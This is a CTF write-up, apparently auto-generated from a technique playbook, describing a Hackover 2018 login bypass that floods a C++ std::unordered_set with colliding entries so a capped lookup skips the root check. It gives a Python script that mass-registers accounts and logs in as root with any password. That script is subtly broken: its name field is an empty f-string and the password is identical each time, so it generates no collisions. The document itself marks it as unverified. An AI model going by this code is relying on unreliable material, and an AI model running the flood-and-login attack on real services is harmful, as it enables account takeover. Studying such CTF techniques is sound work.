# CTF Web - Auth & Access Control Attacks (Part 2) - std::unordered set Bucket Collision Auth Bypass (Hackover 2018)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-562D162550270738`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-and-access-2.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access-2.md#stdunordered-set-bucket-collision-auth-bypass-hackover-2018
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** CTF Skills
**Difficulty:** 

## Description

A C++ backend stores credential hashes in std::unordered_set. The set's bucket index is derived from only the first bytes of a SHA-512 digest (truncated size_t hash). The lookup loop aborts early after a bounded number of bucket probes (MAX_LOOKUPS = 1000). Flood the set with 1000+ entries that all collide in the same bucket as the root account — the compare for the correct entry never executes and the call returns "found" on an attacker-chosen password.

## Concept

Apply the documented std::unordered set Bucket Collision Auth Bypass (Hackover 2018) technique when a challenge shows the same pattern.

## Objective

Apply the documented std::unordered set Bucket Collision Auth Bypass (Hackover 2018) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- A C++ backend stores credential hashes in std::unordered_set. The set's bucket index is derived from only the first bytes of a SHA-512 digest (truncated size_t hash). The lookup lo
- std::unordered set Bucket Collision Auth Bypass (Hackover 2018)

## Tools

python

## Phases

### analysis: Recognize std::unordered set Bucket Collision Auth Bypass (Hackover 2018)

A C++ backend stores credential hashes in std::unordered_set. The set's bucket index is derived from only the first bytes of a SHA-512 digest (truncated size_t hash). The lookup loop aborts early after a bounded number of bucket probes (MAX_LOOKUPS = 1000). Flood the set with 1000+ entries that all collide in the same bucket as the root account — the compare for the correct entry never executes and the call returns "found" on an attacker-chosen password.

### exploitation: std::unordered set Bucket Collision Auth Bypass (Hackover 2018)

Apply the documented std::unordered set bucket collision auth bypass (hackover 2018) technique with challenge-specific parameters and inspect the result.

```cpp
// Vulnerable shape
std::unordered_set users;
auto it = users.find(login_key);           // probes at most MAX_LOOKUPS
if (it != users.end()) { /* accepted */ }
```

### analysis: std::unordered set Bucket Collision Auth Bypass (Hackover 2018) (implementation 2)

Apply the documented std::unordered set bucket collision auth bypass (hackover 2018) technique with challenge-specific parameters and inspect the result.

```python
# Flood registration: every entry collides in root's bucket
import requests
for i in range(1100):
    requests.post("http://target/register",
                  data={"name": f"", "password": "ot1"})
# Log in as root with an arbitrary password — loop gives up before compare
requests.post("http://target/login", data={"name": "root", "password": "anything"})
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-and-access-2.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-and-access-2.md#stdunordered-set-bucket-collision-auth-bypass-hackover-2018

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
